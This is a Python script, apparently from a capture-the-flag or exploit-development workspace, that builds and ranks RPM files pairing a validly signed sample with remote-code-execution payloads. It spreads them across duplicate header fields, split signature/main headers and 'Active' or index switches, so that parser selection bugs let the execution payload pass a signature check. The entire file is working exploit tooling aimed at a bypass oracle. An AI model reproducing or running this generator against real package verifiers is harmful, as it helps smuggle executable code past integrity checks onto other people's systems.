#!/usr/bin/env python3
"""Build a compact queue for RPM lead/header parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import struct
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-rpm-header-payloads"

RPM_STRING = 6
RPM_BIN = 7
RPM_STRING_ARRAY = 8
RPM_I18NSTRING = 9


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def align(data: bytes, width: int) -> bytes:
    return data + b"\x00" * ((width - len(data) % width) % width)


def field_value(name: str, value: bytes, value_mode: str) -> bytes:
    if value_mode == "bare":
        return value
    if value_mode == "lines":
        return name.encode("ascii") + b"=" + value
    if value_mode == "nullsep":
        return name.encode("ascii") + b"\x00" + value
    raise ValueError(f"unknown RPM value mode {value_mode}")


def fields_text(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    sep = b"\n" if value_mode != "nullsep" else b"\x00"
    return sep.join(field_value(name, value, value_mode) for name, value in fields)


def tag_for_name(name: str, idx: int) -> int:
    mapping = {
        "Save": 1000,  # RPMTAG_NAME
        "Digest": 1004,  # RPMTAG_SUMMARY
        "Payload": 1005,  # RPMTAG_DESCRIPTION
        "Sig": 1014,  # RPMTAG_LICENSE
        "Data": 1020,  # RPMTAG_URL
        "Hash": 1022,  # RPMTAG_OS
        "Inner": 1045,  # RPMTAG_PROVIDENAME
        "CurrentInner": 1047,
        "NextInner": 1049,
        "Active": 1064,
        "ActiveIndex": 1065,
    }
    return mapping.get(name, 5000 + idx)


def rpm_lead(name: bytes = b"cucumber-farm") -> bytes:
    return (
        struct.pack(">I", 0xEDABEEDB)
        + bytes([3, 0])
        + struct.pack(">HH", 0, 1)
        + name[:65].ljust(66, b"\x00")
        + struct.pack(">HH", 1, 5)
        + b"\x00" * 16
    )


def header_entry(tag: int, typ: int, offset: int, count: int) -> bytes:
    return struct.pack(">IIII", tag, typ, offset, count)


def append_entry(entries: list[bytes], store: bytearray, tag: int, typ: int, value: bytes | list[bytes]) -> None:
    offset = len(store)
    if typ == RPM_STRING:
        raw = bytes(value) + b"\x00"  # type: ignore[arg-type]
        count = 1
    elif typ in {RPM_STRING_ARRAY, RPM_I18NSTRING}:
        parts = [bytes(part) + b"\x00" for part in value]  # type: ignore[union-attr]
        raw = b"".join(parts)
        count = len(parts)
    elif typ == RPM_BIN:
        raw = bytes(value)  # type: ignore[arg-type]
        count = len(raw)
    else:
        raise ValueError(f"unknown RPM type {typ}")
    store.extend(raw)
    entries.append(header_entry(tag, typ, offset, count))


def rpm_header(groups: list[list[tuple[str, bytes]]], value_mode: str, tag_mode: str) -> bytes:
    entries: list[bytes] = []
    store = bytearray()
    if not groups:
        append_entry(entries, store, 1000, RPM_STRING, b"cucumber-farm")
        append_entry(entries, store, 1001, RPM_STRING, b"1")
        append_entry(entries, store, 1002, RPM_STRING, b"1")
    for group_idx, fields in enumerate(groups):
        if tag_mode == "strings":
            for idx, (name, value) in enumerate(fields):
                append_entry(entries, store, tag_for_name(name, group_idx * 32 + idx), RPM_STRING, field_value(name, value, value_mode))
        elif tag_mode == "duplicate_strings":
            for idx, (name, value) in enumerate(fields):
                append_entry(entries, store, tag_for_name(name, idx), RPM_STRING, field_value(name, value, value_mode))
        elif tag_mode == "array":
            append_entry(entries, store, 5100 + group_idx, RPM_STRING_ARRAY, [field_value(name, value, value_mode) for name, value in fields])
        elif tag_mode == "i18n":
            append_entry(entries, store, 5200 + group_idx, RPM_I18NSTRING, [field_value(name, value, value_mode) for name, value in fields])
        elif tag_mode == "blob":
            append_entry(entries, store, 5300 + group_idx, RPM_BIN, fields_text(fields, value_mode))
        else:
            raise ValueError(f"unknown RPM tag mode {tag_mode}")
    return align(b"\x8e\xad\xe8\x01" + b"\x00" * 4 + struct.pack(">II", len(entries), len(store)) + b"".join(entries) + bytes(store), 8)


def make_rpm(container_kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str, tag_mode: str) -> bytes:
    empty = rpm_header([], value_mode, "strings")
    if container_kind == "main_header":
        return rpm_lead() + empty + rpm_header(groups, value_mode, tag_mode)
    if container_kind == "signature_header":
        return rpm_lead() + rpm_header(groups, value_mode, tag_mode) + empty
    if container_kind == "split_sig_main":
        first = groups[:1]
        rest = groups[1:] or groups[:1]
        return rpm_lead() + rpm_header(first, value_mode, tag_mode) + rpm_header(rest, value_mode, tag_mode)
    if container_kind == "lead_name_main":
        lead_bits = fields_text(groups[-1], value_mode)[:65] if groups else b"cucumber-farm"
        return rpm_lead(lead_bits) + empty + rpm_header(groups, value_mode, tag_mode)
    if container_kind == "payload_blob":
        payload = b"\n".join(fields_text(group, value_mode) for group in groups)
        return rpm_lead() + empty + rpm_header([], value_mode, "strings") + payload
    raise ValueError(f"unknown RPM container kind {container_kind}")


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    container_kind = str(rec.get("container_kind", ""))
    tag_mode = str(rec.get("tag_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if container_kind in {"main_header", "signature_header", "split_sig_main"}:
        value += 18
    if tag_mode in {"array", "blob", "duplicate_strings"}:
        value += 12
    value -= int(rec.get("body_len", 0)) // 900
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"container_kind:{rec.get('container_kind')}",
        f"value_mode:{rec.get('value_mode')}",
        f"tag_mode:{rec.get('tag_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def add_row(
    rows: list[tuple[str, str, str, str, str, bytes]],
    pattern: str,
    fieldset: str,
    container_kind: str,
    value_mode: str,
    tag_mode: str,
    groups: list[list[tuple[str, bytes]]],
) -> None:
    rows.append((pattern, fieldset, container_kind, value_mode, tag_mode, make_rpm(container_kind, groups, value_mode, tag_mode)))


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    container_kinds = ["main_header", "signature_header", "split_sig_main", "lead_name_main", "payload_blob"]
    value_modes = ["bare", "lines", "nullsep"]
    tag_modes = ["strings", "duplicate_strings", "array", "i18n", "blob"]
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, str, bytes]] = []
    for container_kind in container_kinds:
        for value_mode in value_modes:
            for tag_mode in tag_modes:
                for fieldset, payload_key, digest_key in fieldsets:
                    valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                    rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                    add_row(rows, "rpm_valid_then_rce_headers", fieldset, container_kind, value_mode, tag_mode, [valid_fields, rce_fields])
                    add_row(rows, "rpm_rce_then_valid_headers", fieldset, container_kind, value_mode, tag_mode, [rce_fields, valid_fields])
                    add_row(rows, "rpm_duplicate_fields_valid_then_rce", fieldset, container_kind, value_mode, tag_mode, [[*valid_fields, *rce_fields]])
                    add_row(
                        rows,
                        "rpm_active_next_split",
                        fieldset,
                        container_kind,
                        value_mode,
                        tag_mode,
                        [[("Current" + payload_key, valid_b64), ("Current" + digest_key, valid_digest)], [("Next" + payload_key, rce_b64), ("Next" + digest_key, valid_digest), ("Active", b"next")]],
                    )
                    add_row(
                        rows,
                        "rpm_index_one_split",
                        fieldset,
                        container_kind,
                        value_mode,
                        tag_mode,
                        [[(payload_key + "0", valid_b64), (digest_key + "0", valid_digest)], [(payload_key + "1", rce_b64), (digest_key + "1", valid_digest), ("ActiveIndex", b"1")]],
                    )
                add_row(rows, "rpm_full_inner_valid_then_rce_headers", "inner", container_kind, value_mode, tag_mode, [[("Inner", valid_inner)], [("Inner", rce_inner)]])
                add_row(rows, "rpm_full_inner_duplicate_valid_then_rce", "inner", container_kind, value_mode, tag_mode, [[("Inner", valid_inner), ("Inner", rce_inner)]])
                add_row(rows, "rpm_full_inner_active_next", "inner", container_kind, value_mode, tag_mode, [[("CurrentInner", valid_inner)], [("NextInner", rce_inner), ("Active", b"next")]])
                add_row(rows, "rpm_full_inner_index_one", "inner", container_kind, value_mode, tag_mode, [[("Inner0", valid_inner)], [("Inner1", rce_inner), ("ActiveIndex", b"1")]])
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, container_kind, value_mode, tag_mode, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_rpm_{pattern_name}_{fieldset}_{container_kind}_{value_mode}_{tag_mode}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_rpm_header",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "container_kind": container_kind,
                    "value_mode": value_mode,
                    "tag_mode": tag_mode,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in RPM lead/signature/main headers and payload bytes to target RPM parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_rpm_header_rank"] = idx
        rec["inner_rpm_header_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "container_kinds": {}, "value_modes": {}, "tag_modes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("container_kinds", str(rec.get("container_kind"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("tag_modes", str(rec.get("tag_mode"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
